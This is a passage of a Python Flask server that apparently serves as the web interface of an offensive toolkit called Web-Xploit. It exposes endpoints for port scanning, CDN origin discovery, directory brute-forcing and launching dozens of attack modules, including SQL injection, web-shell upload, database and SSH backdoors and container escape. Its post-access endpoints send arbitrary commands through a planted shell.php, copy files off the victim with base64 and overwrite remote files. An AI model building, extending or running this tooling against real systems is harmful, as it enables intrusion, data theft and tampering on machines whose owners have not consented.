"""
Flask server that serves the red hacker UI and exposes the Web-Xploit
modules through small JSON endpoints + an SSE terminal stream.
"""
import json
import os
import queue
import re
import sys
import threading
import time
import traceback
import types
import webbrowser

_BASE = os.path.dirname(os.path.abspath(__file__))
_REPO_ROOT = os.path.dirname(_BASE)

if _REPO_ROOT not in sys.path:
    sys.path.insert(0, _REPO_ROOT)
if _BASE not in sys.path:
    sys.path.insert(0, _BASE)

if "web_gui" not in sys.modules:
    pkg = types.ModuleType("web_gui")
    pkg.__path__ = [_BASE]
    pkg.__file__ = os.path.join(_BASE, "__init__.py")
    sys.modules["web_gui"] = pkg

try:
    from web_gui import runner
except ImportError:
    import runner

from flask import Flask, Response, jsonify, render_template, request, send_from_directory


# ------------------------------------------------------------------ factory
def create_app() -> Flask:
    app = Flask(
        __name__,
        template_folder=os.path.join(_BASE, "templates"),
        static_folder=os.path.join(_BASE, "static"),
        static_url_path="/static",
    )
    app.config["JSON_SORT_KEYS"] = False

    # Also support /web-gui/static and /static for legacy/direct asset links
    @app.route("/static/<path:filename>")
    @app.route("/web-gui/static/<path:filename>")
    def serve_static(filename):
        resp = send_from_directory(os.path.join(_BASE, "static"), filename)
        resp.headers["Cache-Control"] = "no-cache, no-store, must-revalidate"
        return resp

    @app.route("/style.css")
    def serve_root_style():
        resp = send_from_directory(os.path.join(_BASE, "static"), "style.css", mimetype="text/css")
        resp.headers["Cache-Control"] = "no-cache, no-store, must-revalidate"
        return resp

    @app.route("/app.js")
    @app.route("/cyber_core.js")
    def serve_root_js():
        resp = send_from_directory(os.path.join(_BASE, "static"), "app.js", mimetype="application/javascript")
        resp.headers["Cache-Control"] = "no-cache, no-store, must-revalidate"
        return resp

    # ------------------------------------------------------------- pages
    @app.route("/")
    def index() -> str:
        return render_template("index.html")

    # ------------------------------------------------- SSE terminal stream
    @app.route("/stream")
    def stream() -> Response:
        sub_queue = runner.register_subscriber()

        def generate():
            try:
                # Immediate initial packet
                yield f"data: {json.dumps({'type': 'log', 'line': '[✓] Live event stream connected', 'level': 'system'})}\n\n"
                while True:
                    try:
                        msg = sub_queue.get(timeout=1.5)
                        yield f"data: {json.dumps(msg)}\n\n"
                    except queue.Empty:
                        yield ": keepalive\n\n"
            except GeneratorExit:
                pass
            finally:
                runner.unregister_subscriber(sub_queue)

        return Response(
            generate(),
            mimetype="text/event-stream",
            headers={
                "Cache-Control": "no-cache",
                "X-Accel-Buffering": "no",
                "Connection": "keep-alive",
            },
        )

    # ------------------------------------------------------- system info
    @app.route("/api/system_info", methods=["GET"])
    def api_system_info():
        try:
            from Design.header import BANNER
            from modules.jsonreader import read_app_data
            from modules.attack_menu import AttackType
            data = read_app_data()
            mod_count = len(AttackType)
        except Exception:
            BANNER = "WEB-XPLOIT"
            data = {"version": "2.3.0", "author": "Mikey", "last_updated_at": "2026-11-27"}
            mod_count = 64

        return jsonify({
            "banner": BANNER.strip("\n"),
            "author": data.get("author", "Mikey"),
            "version": data.get("version", "2.3.0"),
            "last_updated": data.get("last_updated_at", "2026-11-27"),
            "module_count": mod_count,
            "loaded_modules": mod_count,
            "status": "ONLINE",
        })

    # ----------------------------------------------------------- scan API
    _SCAN_PROFILES = {
        "web": ["http", "https"],
        "db": ["mysql", "postgres", "mssql", "mongodb", "redis", "elasticsearch", "memcached"],
        "remote": ["ftp", "ssh", "smtp", "telnet", "vnc", "rdp", "ldap"],
    }

    @app.route("/api/scan", methods=["POST"])
    def api_scan():
        data = request.get_json(silent=True) or {}
        host = (data.get("host") or "").strip()
        profile = (data.get("profile") or "all").strip().lower()
        services = data.get("services") or _SCAN_PROFILES.get(profile) or None
        if not host:
            return jsonify({"error": "host required"}), 400

        def _work() -> None:
            from modules.port_scanner import scan_target, render_scan_summary
            from modules.origin_ip import is_cdn_ip
            import socket

            runner.emit(f"[scan] Probing target {host} ...", "info")

            # Check if domain is behind CDN
            is_cdn = False
            try:
                resolved_ips = [info[4][0] for info in socket.getaddrinfo(host, None)]
                cdn_hits = [ip for ip in resolved_ips if is_cdn_ip(ip)]
                if cdn_hits:
                    is_cdn = True
                    runner.emit(
                        f"[!] Notice: '{host}' resolved to CDN/Cloudflare IP ({', '.join(cdn_hits[:2])})",
                        "warning",
                    )
                    runner.emit("    Use the CDN Bypass / Origin tab to discover backend server IP.", "warning")
            except Exception:
                pass

            targets = scan_target(host, services)
            try:
                render_scan_summary(host, targets)
            except Exception:
                pass

            runner.push_result(
                "scan",
                {
                    "host": host,
                    "is_cdn": is_cdn,
                    "targets": [
                        {
                            "host": t.host,
                            "port": t.port,
                            "service": t.service,
                            "version": t.version,
                        }
                        for t in targets
                    ],
                },
            )

        runner.run_in_thread(_work, kind="scan")
        return jsonify({"status": "started"})

    # -------------------------------------------------------- attacks API
    @app.route("/api/attacks", methods=["POST"])
    def api_attacks():
        data = request.get_json(silent=True) or {}
        service = (data.get("service") or "").strip().lower()
        try:
            from modules.attack_registry import get_attacks, get_label
            items = [
                {"value": a.value, "label": get_label(a)}
                for a in get_attacks(service)
            ]
            return jsonify({"service": service, "attacks": items})
        except Exception as exc:
            return jsonify({"error": str(exc)}), 500

    # ---------------------------------------------------- all attacks API
    @app.route("/api/all_attacks", methods=["GET"])
    def api_all_attacks():
        try:
            from modules.attack_menu import AttackType
            from modules.attack_registry import ATTACK_LABELS, get_label
            from modules.attacks.full_auto import _ATTACK_BRIEF

            categories = {
                "auto": {
                    "title": "★ Automated Exploitation",
                    "items": [AttackType.FULL_AUTO, AttackType.AUTO_PWN],
                },
                "web": {
                    "title": "🌐 Web & API Vulnerabilities",
                    "items": [
                        AttackType.WEB_SQLI_EXTRACT, AttackType.WEB_LFI_RCE, AttackType.WEB_SSTI,
                        AttackType.WEB_SSRF, AttackType.WEB_XXE, AttackType.WEB_SHELL_UPLOAD,
                        AttackType.WEB_DESER, AttackType.WEB_OPEN_REDIRECT, AttackType.WEB_HOST_HEADER,
                        AttackType.WEB_SMUGGLING, AttackType.WEB_CACHE_POISON, AttackType.WEB_CSRF,
                        AttackType.WEB_WP_SCANNER, AttackType.WEB_API_SCAN, AttackType.WEB_SECRETS_SCAN,
                        AttackType.WEB_GRAPHQL, AttackType.HTTP_SCANNER, AttackType.DIR_MAP,
                        AttackType.EXPLOIT_UPLOAD, AttackType.SSL_SCAN,
                        AttackType.SOURCE_FILE_INTEL,
                    ],
                },
                "auth": {
                    "title": "🔐 Authentication & Credentials",
                    "items": [
                        AttackType.COOKIE_JWT,
                        AttackType.WEB_AUTH_BYPASS, AttackType.WEB_JWT_ATTACK,
                        AttackType.WEB_PHP_TYPE_JUGGLING, AttackType.WEB_NOSQL_INJECTION,
                        AttackType.BRUTEFORCE, AttackType.DICTIONARY, AttackType.WORDLIST,
                        AttackType.HTTP_BRUTEFORCE, AttackType.CRED_SNIFFER,
                    ],
                },
                "db": {
                    "title": "🗄 Database Penetration",
                    "items": [
                        AttackType.MYSQL_EXPLOIT, AttackType.MYSQL_UDF, AttackType.MYSQL_BACKDOOR,
                        AttackType.MYSQL_AUTH_BYPASS, AttackType.CONFIG_ENUM, AttackType.REDIS_SCAN,
                        AttackType.REDIS_RCE, AttackType.MONGO_ENUM, AttackType.POSTGRES_SCAN,
                        AttackType.MSSQL_SCAN,
                    ],
                },
                "infra": {
                    "title": "📡 Network & Infrastructure",
                    "items": [
                        AttackType.VULN_SCAN, AttackType.FTP_ANON, AttackType.FTP_BOUNCE,
                        AttackType.FTP_PROFTPD_MODCOPY, AttackType.FTP_VSFTPD_BACKDOOR,
                        AttackType.FTP_WEBSHELL, AttackType.SSH_BRUTEFORCE, AttackType.SSH_SCANNER,
                        AttackType.SSH_KEY_BACKDOOR, AttackType.SSH_USER_ENUM,
                        AttackType.SMTP_ENUM, AttackType.SMTP_BRUTEFORCE, AttackType.SMTP_RELAY,
                        AttackType.SMTP_SPOOF_CHAIN, AttackType.SMTP_HEADER_INJECTION,
                        AttackType.DOCKER_ESCAPE, AttackType.KUBE_SECRETS, AttackType.ELASTIC_DUMP,
                        AttackType.MEMCACHED_DUMP, AttackType.VNC_SCAN, AttackType.LDAP_ENUM,
                        AttackType.TELNET_BRUTE, AttackType.SUBDOMAIN_ENUM,
                    ],
                },
            }

            def _get_severity(atk_val):
                val = str(atk_val).lower()
                if any(k in val for k in ('rce', 'sqli', 'udf', 'backdoor', 'shell', 'escape', 'deser', 'pwn', 'full_auto')):
                    return 'Critical'
                if any(k in val for k in ('bypass', 'lfi', 'ssti', 'ssrf', 'xxe', 'jwt', 'brute', 'dump', 'secrets')):
                    return 'High'
                if any(k in val for k in ('scan', 'enum', 'redirect', 'csrf', 'poison', 'smuggling')):
                    return 'Medium'
                return 'Info'

            result = {}
            for cat_id, cat_info in categories.items():
                items_list = []
                for atk in cat_info["items"]:
                    items_list.append({
                        "id": atk.value,
                        "value": atk.value,
                        "name": get_label(atk),
                        "label": get_label(atk),
                        "desc": _ATTACK_BRIEF.get(atk, "Advanced pentesting payload module."),
                        "brief": _ATTACK_BRIEF.get(atk, "Advanced pentesting payload module."),
                        "severity": _get_severity(atk.value),
                    })
                result[cat_id] = {
                    "title": cat_info["title"],
                    "attacks": items_list,
                    "items": items_list,
                }

            return jsonify({"categories": result, "total": len(AttackType)})
        except Exception as exc:
            return jsonify({"error": str(exc)}), 500

    # ---------------------------------------------------- wordlists API
    @app.route("/api/wordlists", methods=["GET"])
    def api_wordlists():
        wl_dir = os.path.join(_REPO_ROOT, "wordlists")
        lists = []
        if os.path.isdir(wl_dir):
            for f in sorted(os.listdir(wl_dir)):
                p = os.path.join(wl_dir, f)
                if os.path.isfile(p) and not f.startswith("."):
                    lists.append({"name": f, "path": p, "size": os.path.getsize(p)})
        return jsonify({"wordlists": lists})

    # -------------------------------------------------- downloads & artifacts API
    @app.route("/api/downloads", methods=["GET"])
    def api_downloads():
        from modules.downloads import DEFAULT_DOWNLOAD_DIR
        result = {}
        if os.path.isdir(DEFAULT_DOWNLOAD_DIR):
            for host in sorted(os.listdir(DEFAULT_DOWNLOAD_DIR)):
                hpath = os.path.join(DEFAULT_DOWNLOAD_DIR, host)
                if not os.path.isdir(hpath) or host.startswith("."):
                    continue
                files = []
                for root, _, fnames in os.walk(hpath):
                    for fname in sorted(fnames):
                        if fname.startswith("."):
                            continue
                        fpath = os.path.join(root, fname)
                        rel = os.path.relpath(fpath, DEFAULT_DOWNLOAD_DIR)
                        subdir = os.path.relpath(root, hpath)
                        files.append({
                            "name": fname,
                            "path": rel,
                            "subdir": "" if subdir == "." else subdir,
                            "size": os.path.getsize(fpath),
                            "modified": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(os.path.getmtime(fpath))),
                        })
                result[host] = files
        return jsonify({"downloads": result, "total_hosts": len(result)})

    @app.route("/api/file_content", methods=["GET"])
    def api_file_content():
        from modules.downloads import DEFAULT_DOWNLOAD_DIR
        import gzip, string, re
        rel_path = request.args.get("path", "").strip()
        if not rel_path or ".." in rel_path:
            return jsonify({"error": "invalid path"}), 400
        full_path = os.path.join(DEFAULT_DOWNLOAD_DIR, rel_path)
        if not os.path.isfile(full_path):
            return jsonify({"error": "file not found"}), 404

        try:
            with open(full_path, "rb") as f:
                raw = f.read(500000)

            text = None
            if not raw.startswith(b"\x1f\x8b") and not raw.startswith(b"\x1f\xef\xbf\xbd"):
                try:
                    decoded = raw.decode("utf-8")
                    if "\x00" not in decoded:
                        text = decoded
                except UnicodeDecodeError:
                    pass

            if text is None and raw.startswith(b"\x1f\x8b"):
                try:
                    text = gzip.decompress(raw).decode("utf-8", "replace")
                except Exception:
                    pass

            if text is None:
                printable = set(bytes(string.printable, "ascii"))
                cleaned = [chr(b) if b in printable or b in (10, 13, 9) else " " for b in raw]
                text = re.sub(r" {3,}", "  ", "".join(cleaned)).strip()
                if not text:
                    text = "[Binary or Empty Payload]"

            return jsonify({
                "path": rel_path,
                "name": os.path.basename(full_path),
                "size": os.path.getsize(full_path),
                "content": text,
            })
        except Exception as exc:
            return jsonify({"error": str(exc)}), 500

    @app.route("/api/download_raw", methods=["GET"])
    def api_download_raw():
        from modules.downloads import DEFAULT_DOWNLOAD_DIR
        rel_path = request.args.get("path", "").strip()
        if not rel_path or ".." in rel_path:
            return jsonify({"error": "invalid path"}), 400
        full_path = os.path.join(DEFAULT_DOWNLOAD_DIR, rel_path)
        if not os.path.isfile(full_path):
            return jsonify({"error": "file not found"}), 404
        dir_name = os.path.dirname(full_path)
        file_name = os.path.basename(full_path)
        return send_from_directory(dir_name, file_name, as_attachment=True)

    # --------------------------------------------------- CDN / Origin API
    @app.route("/api/origin", methods=["POST"])
    def api_origin():
        data = request.get_json(silent=True) or {}
        domain = (data.get("domain") or "").strip()
        # Clean domain of scheme and paths if passed
        domain = re.sub(r"^https?://", "", domain).split("/")[0].split(":")[0].strip()
        if not domain:
            return jsonify({"error": "domain required"}), 400

        def _work() -> None:
            from modules.origin_ip import resolve_origin_ips
            runner.emit(f"[origin] Searching for real backend Origin IP for {domain} ...", "info")
            try:
                candidates = resolve_origin_ips(domain, verbose=True)
                runner.push_result("origin", {
                    "domain": domain,
                    "candidates": candidates,
                })
                if candidates:
                    runner.emit(f"[origin] Found {len(candidates)} candidate(s) for {domain}", "success")
                else:
                    runner.emit(f"[origin] No origin IP could be confirmed for {domain}", "warning")
            except Exception as e:
                runner.emit(f"[origin] Error resolving origin: {e}", "error")

        runner.run_in_thread(_work, kind="origin")
        return jsonify({"status": "started"})

    # --------------------------------------------------- Directory Map API
    @app.route("/api/dir_map", methods=["GET", "POST"])
    def api_dir_map():
        data = request.get_json(silent=True) or {}
        url = (
            data.get("url")
            or data.get("target")
            or data.get("host")
            or request.form.get("url")
            or request.form.get("target")
            or request.form.get("host")
            or request.args.get("url")
            or request.args.get("target")
            or request.args.get("host")
            or ""
        ).strip()
        wordlist = (
            data.get("wordlist")
            or request.form.get("wordlist")
            or request.args.get("wordlist")
            or ""
        ).strip()
        host_header = (
            data.get("host_header")
            or request.form.get("host_header")
            or request.args.get("host_header")
            or ""
        ).strip() or None
        port = data.get("port") or request.form.get("port") or request.args.get("port")

        if not url:
            return jsonify({"error": "url or target host required"}), 400

        # Fix missing scheme or typos like http//
        if url.startswith("http//"):
            url = "http://" + url[6:]
        elif url.startswith("https//"):
            url = "https://" + url[7:]
        elif not url.startswith(("http://", "https://")):
            url = f"http://{url}"

        # If a port was specified and is not in url, attach it
        from urllib.parse import urlparse, urlunparse
        try:
            parsed = urlparse(url)
            if port and not parsed.port:
                p_int = int(port)
                netloc = f"{parsed.hostname}:{p_int}" if parsed.hostname else parsed.netloc
                url = urlunparse((parsed.scheme, netloc, parsed.path or "/", parsed.params, parsed.query, parsed.fragment))
        except Exception:
            pass

        def _work() -> None:
            from modules.dir_bruteforce import directory_bruteforce
            from modules.downloads import ensure_dir, host_dir
            wl_path = wordlist

            # Default to directories.txt (1,500 entries) when not specified or fallback needed
            default_candidates = (
                "wordlists/directories.txt",
                "wordlists/directories_large.txt",
                "wordlists/passwords.txt",
                "wordlists/usernames.txt",
            )

            if wl_path and not os.path.isfile(wl_path):
                cand = os.path.join(_REPO_ROOT, "wordlists", os.path.basename(wl_path))
                if os.path.isfile(cand):
                    wl_path = cand
            if not wl_path or not os.path.isfile(wl_path):
                for cand in default_candidates:
                    p = os.path.join(_REPO_ROOT, cand)
                    if os.path.isfile(p):
                        wl_path = p
                        break

            runner.emit(f"[dir_map] Starting directory mapping on {url} ...", "info")
            if wl_path:
                runner.emit(f"[dir_map] Using wordlist: {os.path.basename(wl_path)}", "info")

            try:
                def _on_progress(completed: int, total: int, hit: dict) -> None:
                    if hit and hit.get("interesting"):
                        runner.push_result("dir_hit", hit)
                        loc = f" -> {hit.get('redirect')}" if hit.get("redirect") else ""
                        t_str = f" [{hit.get('title')}]" if hit.get("title") else ""
                        runner.emit(f"[dir_map] [+] {hit.get('status')} {hit.get('path')} ({hit.get('length')}B){loc}{t_str}", "success")
                    elif completed % 50 == 0 or completed == total:
                        runner.emit(f"[dir_map] Progress: {completed}/{total} endpoints probed...", "info")

                results = directory_bruteforce(url, wl_path, host_header=host_header, progress_callback=_on_progress)
                runner.push_result("dir_map", {"url": url, "hits": results})
                runner.emit(f"[dir_map] Completed! Found {len(results)} active endpoint(s)", "success")

                # Save results to downloads/<host>/
                parsed_res = urlparse(url)
                target_host = parsed_res.hostname or "localhost"
                target_port = parsed_res.port or (443 if parsed_res.scheme == "https" else 80)
                out_dir = ensure_dir(host_dir(target_host))
                report_file = os.path.join(out_dir, f"site_directory_map_{target_port}.txt")
                json_file = os.path.join(out_dir, f"site_directory_map_{target_port}.json")
                try:
                    with open(json_file, "w", encoding="utf-8") as fh:
                        json.dump(results, fh, indent=2)
                    with open(report_file, "w", encoding="utf-8") as fh:
                        fh.write(f"SITE DIRECTORY MAP — {target_host}:{target_port} ({time.strftime('%Y-%m-%d %H:%M:%S')})\n")
                        fh.write("=" * 70 + "\n\n")
                        for item in results:
                            loc = f" -> {item.get('redirect', '')}" if item.get("redirect") else ""
                            t_str = f" [{item.get('title', '')}]" if item.get("title") else ""
                            fh.write(f"[{item.get('status')}] {item.get('path')} ({item.get('length')} bytes){loc}{t_str}\n")
                    runner.emit(f"[dir_map] Saved artifacts to downloads/{target_host}/site_directory_map_{target_port}.txt", "info")
                except Exception as save_err:
                    runner.emit(f"[dir_map] Warning saving dump files: {save_err}", "warning")
            except Exception as exc:
                runner.emit(f"[dir_map] Error during scan: {exc}", "error")

        runner.run_in_thread(_work, kind="dir_map")
        return jsonify({"status": "started", "url": url})

    # --------------------------------------------------------- attack API
    @app.route("/api/attack", methods=["POST"])
    def api_attack():
        data = request.get_json(silent=True) or {}
        host = (data.get("host") or "").strip()
        service = (data.get("service") or "").strip().lower()
        port = int(data.get("port") or 0)
        attack_value = (data.get("attack") or "").strip()
        config_params = data.get("config") or {}
        raw_slot = data.get("slot")
        slot = int(raw_slot) if raw_slot in (0, 1, 2, "0", "1", "2") else None

        if not host or not attack_value:
            return jsonify({"error": "host and attack required"}), 400

        def _work() -> None:
            _dispatch(host, service, port, attack_value, config_params)

        runner.run_in_thread(_work, kind="attack", slot=slot)
        return jsonify({"status": "started", "slot": slot})

    # ---- POST-ACCESS: list saved access points ----
    @app.route("/api/access_points", methods=["GET"])
    def api_access_points():
        host = request.args.get("host", "").strip()
        if not host:
            return jsonify({"error": "host required"}), 400
        try:
            import sys
            import os
            sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
            from modules.attacks.post_exploit import load_access_points
            aps = load_access_points(host)
            return jsonify({"host": host, "access_points": aps, "count": len(aps)})
        except Exception as exc:
            return jsonify({"error": str(exc), "access_points": [], "count": 0})

    # ---- POST-ACCESS: web terminal command execution ----
    @app.route("/api/web_terminal", methods=["POST"])
    def api_web_terminal():
        data = request.get_json(silent=True) or {}
        host = (data.get("host") or "").strip()
        port_num = int(data.get("port") or 80)
        shell_path = (data.get("shell_path") or "/shell.php").strip()
        cmd = (data.get("cmd") or "").strip()
        token = (data.get("token") or "").strip()
        tls = bool(data.get("tls", False))

        if not host or not cmd:
            return jsonify({"error": "host and cmd required"}), 400

        try:
            from modules.attacks.web_exploits import _req
            headers = {"User-Agent": "Mozilla/5.0"}
            if token:
                headers["Authorization"] = f"Bearer {token}"
                headers["Cookie"] = f"session={token}; auth={token}"
            resp = _req(host, port_num, tls, shell_path, params={"cmd": cmd}, headers=headers)
            if not resp:
                return jsonify({"output": "(no response)", "status": 0})
            output = (resp.get("body") or b"").decode("utf-8", "replace")
            return jsonify({"output": output, "status": resp.get("status", 0)})
        except Exception as exc:
            return jsonify({"error": str(exc), "output": "", "status": 0})

    # ---- POST-ACCESS: browse remote directory + permissions ----
    @app.route("/api/browse_dir", methods=["POST"])
    def api_browse_dir():
        data = request.get_json(silent=True) or {}
        host = (data.get("host") or "").strip()
        port_num = int(data.get("port") or 80)
        shell_path = (data.get("shell_path") or "/shell.php").strip()
        dir_path = (data.get("path") or "/").strip()
        token = (data.get("token") or "").strip()
        tls = bool(data.get("tls", False))
        if not host:
            return jsonify({"error": "host required"}), 400
        try:
            from modules.attacks.web_exploits import _req
            headers = {"User-Agent": "Mozilla/5.0"}
            if token:
                headers["Authorization"] = f"Bearer {token}"
                headers["Cookie"] = f"session={token}; auth={token}"
            cmd = (
                f"ls -la {dir_path} 2>&1 && echo '--- PERMISSIONS ---' && "
                f"stat -c '%A (%a) owner=%U:%G %n' {dir_path} 2>/dev/null; "
                f"[ -r {dir_path} ] && echo 'READABLE: yes' || echo 'READABLE: no'; "
                f"[ -w {dir_path} ] && echo 'WRITABLE: yes' || echo 'WRITABLE: no'"
            )
            resp = _req(host, port_num, tls, shell_path, params={"cmd": cmd}, headers=headers)
            if not resp or resp.get("status", 0) == 404:
                resp = _req(host, port_num, tls, dir_path, headers=headers, follow_redirects=True)
            if not resp:
                return jsonify({"output": "(no response)", "status": 0})
            output = (resp.get("body") or b"").decode("utf-8", "replace")
            return jsonify({"output": output, "status": resp.get("status", 0)})
        except Exception as exc:
            return jsonify({"error": str(exc), "output": "", "status": 0})

    # ---- POST-ACCESS: download remote file by path ----
    @app.route("/api/download_remote_file", methods=["POST"])
    def api_download_remote_file():
        import base64
        data = request.get_json(silent=True) or {}
        host = (data.get("host") or "").strip()
        port_num = int(data.get("port") or 80)
        shell_path = (data.get("shell_path") or "/shell.php").strip()
        file_path = (data.get("path") or "").strip()
        token = (data.get("token") or "").strip()
        tls = bool(data.get("tls", False))
        if not host or not file_path:
            return jsonify({"error": "host and path required"}), 400
        try:
            from modules.attacks.web_exploits import _req
            from modules.downloads import save_bytes
            headers = {"User-Agent": "Mozilla/5.0"}
            if token:
                headers["Authorization"] = f"Bearer {token}"
                headers["Cookie"] = f"session={token}; auth={token}"
            body = b""
            resp = _req(host, port_num, tls, file_path, headers=headers, follow_redirects=True)
            if resp and resp.get("status") == 200:
                body = resp.get("body") or b""
            if not body and shell_path:
                r2 = _req(host, port_num, tls, shell_path,
                          params={"cmd": f"base64 {file_path} 2>/dev/null"}, headers=headers)
                if r2:
                    try:
                        body = base64.b64decode((r2.get("body") or b"").strip())
                    except Exception:
                        pass
            if not body:
                return jsonify({"error": f"Could not retrieve {file_path}", "saved": ""}), 404
            fname = os.path.basename(file_path) or "downloaded_file"
            saved = save_bytes(body, fname, host=host, subdir="extracted")
            return jsonify({"saved": saved, "bytes": len(body), "preview": body[:1000].decode("utf-8", "replace")})
        except Exception as exc:
            return jsonify({"error": str(exc)}), 500

    # ---- POST-ACCESS: modify / write remote file ----
    @app.route("/api/modify_file", methods=["POST"])
    def api_modify_file():
        import base64
        data = request.get_json(silent=True) or {}
        host = (data.get("host") or "").strip()
        port_num = int(data.get("port") or 80)
        shell_path = (data.get("shell_path") or "/shell.php").strip()
        file_path = (data.get("path") or "").strip()
        content = data.get("content") or ""
        token = (data.get("token") or "").strip()
        tls = bool(data.get("tls", False))
        if not host or not file_path:
            return jsonify({"error": "host and path required"}), 400
        try:
            from modules.attacks.web_exploits import _req
            headers = {"User-Agent": "Mozilla/5.0"}
            if token:
                headers["Authorization"] = f"Bearer {token}"
                headers["Cookie"] = f"session={token}; auth={token}"
            b64 = base64.b64encode(content.encode("utf-8")).decode("ascii")
            cmd = f"echo {b64} | base64 -d > {file_path} 2>&1 && ls -la {file_path}"
            resp = _req(host, port_num, tls, shell_path, params={"cmd": cmd}, headers=headers)
            if not resp:
                return jsonify({"error": "No response from shell", "output": ""}), 502
            output = (resp.get("body") or b"").decode("utf-8", "replace")
            return jsonify({"output": output, "status": resp.get("status", 0)})
        except Exception as exc:
            return jsonify({"error": str(exc)}), 500

    # ---- POST-ACCESS: trigger harvest ----
    @app.route("/api/post_access", methods=["POST"])
    def api_post_access():
        data = request.get_json(silent=True) or {}
        host = (data.get("host") or "").strip()
        port_num = int(data.get("port") or 80)
        service = (data.get("service") or "http").strip().lower()
        access_method = data.get("access_method") or {}

        if not host:
            return jsonify({"error": "host required"}), 400

        def _work() -> None:
            try:
                from modules.target import TargetInfo
                from modules.attack_config import AttackConfig
                from modules.attacks.post_exploit import harvest_all
                target = TargetInfo(host=host, port=port_num, service=service, version="")
                config = AttackConfig(attack_type=None, http_use_tls=(service == "https"))
                summary = harvest_all(target, config, access_method)
                runner.emit(
                    f"[harvest] Complete — {summary.get('saved_files', 0)} files, "
                    f"{summary.get('total_bytes', 0):,} bytes",
                    "success",
                )
            except Exception as exc:
                runner.emit(f"[harvest] Error: {exc}", "error")

        runner.run_in_thread(_work, kind="harvest")
        return jsonify({"status": "started"})

    # -------------------------------------------------- domain info & CDN helper
    def _collect_domain_info(domain: str) -> dict:
        import ipaddress
        import socket
        import subprocess
        import urllib.request

        is_ip = False
        try:
            ipaddress.ip_address(domain)
            is_ip = True
        except ValueError:
            pass

        result = {
            "domain": domain,
            "is_ip": is_ip,
            "ip": domain if is_ip else None,
            "all_ips": [domain] if is_ip else [],
            "is_cdn": False,
            "proxied": False,
            "cdn_name": None,
            "cdn_evidence": [],
            "whois": {"registrar": None, "creation_date": None, "expiry_date": None, "owner": None, "country": None, "name_servers": []},
            "dns": {"mx": [], "ns": []},
        }

        if not is_ip:
            try:
                ips = sorted(set(info[4][0] for info in socket.getaddrinfo(domain, None)))
                result["ip"] = ips[0] if ips else None
                result["all_ips"] = ips
            except Exception:
                pass

        # 1. CDN IP range check
        try:
            from modules.origin_ip import is_cdn_ip
            for ip in result["all_ips"]:
                if is_cdn_ip(ip):
                    result["is_cdn"] = True
                    result["proxied"] = True
                    result["cdn_name"] = "Cloudflare / Fastly CDN Range"
                    result["cdn_evidence"].append(f"IP {ip} matches known CDN CIDR")
        except Exception:
            pass

        # 2. HTTP proxy / CDN header check (lightweight timeout)
        for scheme in ("https", "http"):
            try:
                req = urllib.request.Request(
                    f"{scheme}://{domain}/",
                    method="HEAD",
                    headers={"User-Agent": "Mozilla/5.0"},
                )
                with urllib.request.urlopen(req, timeout=2.0) as resp:
                    hdrs = {k.lower(): v for k, v in resp.headers.items()}
                    if "cf-ray" in hdrs or "cloudflare" in hdrs.get("server", "").lower():
                        result["is_cdn"] = True
                        result["proxied"] = True
                        result["cdn_name"] = "Cloudflare"
                        result["cdn_evidence"].append(f"HTTP header CF-Ray / Server: {hdrs.get('server', 'cloudflare')}")
                    elif "x-amz-cf-id" in hdrs or "cloudfront" in hdrs.get("via", "").lower():
                        result["is_cdn"] = True
                        result["proxied"] = True
                        result["cdn_name"] = "AWS CloudFront"
                        result["cdn_evidence"].append("HTTP CloudFront header detected")
                    elif "x-fastly-request-id" in hdrs or "fastly" in hdrs.get("via", "").lower():
                        result["is_cdn"] = True
                        result["proxied"] = True
                        result["cdn_name"] = "Fastly"
                        result["cdn_evidence"].append("HTTP Fastly header detected")
                    elif "x-sucuri-id" in hdrs or "sucuri" in hdrs.get("server", "").lower():
                        result["is_cdn"] = True
                        result["proxied"] = True
                        result["cdn_name"] = "Sucuri WAF"
                        result["cdn_evidence"].append("HTTP Sucuri WAF header detected")
                    elif "akamai" in hdrs.get("server", "").lower() or "x-akamai-transformed" in hdrs:
                        result["is_cdn"] = True
                        result["proxied"] = True
                        result["cdn_name"] = "Akamai CDN"
                        result["cdn_evidence"].append("HTTP Akamai header detected")
                    break
            except Exception:
                continue

        if is_ip:
            return result

        # 3. RDAP lookup (domain owner, registrar, dates, nameservers)
        try:
            from modules.subdomain_finder import _rdap_lookup
            rdap = _rdap_lookup(domain, timeout=4)
            if rdap.registrar:
                result["whois"]["registrar"] = rdap.registrar
            if rdap.creation_date:
                result["whois"]["creation_date"] = rdap.creation_date
            if rdap.expiration_date:
                result["whois"]["expiry_date"] = rdap.expiration_date
            if rdap.owner:
                result["whois"]["owner"] = rdap.owner
            if rdap.name_servers:
                result["whois"]["name_servers"] = rdap.name_servers[:6]
        except Exception:
            pass

        # 4. System whois fallback for missing fields
        if not result["whois"]["registrar"] or not result["whois"]["owner"]:
            try:
                wh = subprocess.run(["whois", domain], capture_output=True, text=True, timeout=6)
                if wh.returncode == 0 and wh.stdout:
                    whois_text = wh.stdout
                    def _whois_field(text, keys):
                        for key in keys:
                            for line in text.splitlines():
                                if line.lower().startswith(key.lower() + ":"):
                                    val = line.split(":", 1)[-1].strip()
                                    if val:
                                        return val
                        return None
                    result["whois"]["registrar"] = result["whois"]["registrar"] or _whois_field(whois_text, ["Registrar", "registrar"])
                    result["whois"]["creation_date"] = result["whois"]["creation_date"] or _whois_field(whois_text, ["Creation Date", "created", "Domain Registration Date"])
                    result["whois"]["expiry_date"] = result["whois"]["expiry_date"] or _whois_field(whois_text, ["Registry Expiry Date", "Expiry Date", "paid-till"])
                    result["whois"]["owner"] = result["whois"]["owner"] or _whois_field(whois_text, ["Registrant Organization", "Registrant Name", "org", "owner"])
                    result["whois"]["country"] = result["whois"]["country"] or _whois_field(whois_text, ["Registrant Country", "country"])
            except Exception:
                pass

        # 5. DNS MX & NS via dig
        try:
            dig_mx = subprocess.run(["dig", "+short", "MX", domain], capture_output=True, text=True, timeout=3)
            if dig_mx.returncode == 0:
                result["dns"]["mx"] = [l.strip() for l in dig_mx.stdout.strip().splitlines() if l.strip()][:5]
        except Exception:
            pass
        try:
            dig_ns = subprocess.run(["dig", "+short", "NS", domain], capture_output=True, text=True, timeout=3)
            if dig_ns.returncode == 0:
                ns_list = [l.strip().rstrip(".") for l in dig_ns.stdout.strip().splitlines() if l.strip()][:6]
                result["dns"]["ns"] = ns_list
                if not result["whois"]["name_servers"]:
                    result["whois"]["name_servers"] = ns_list
        except Exception:
            pass

        return result

    @app.route("/api/domain_info", methods=["POST"])
    def api_domain_info():
        data = request.get_json(silent=True) or {}
        domain = (data.get("domain") or data.get("host") or "").strip()
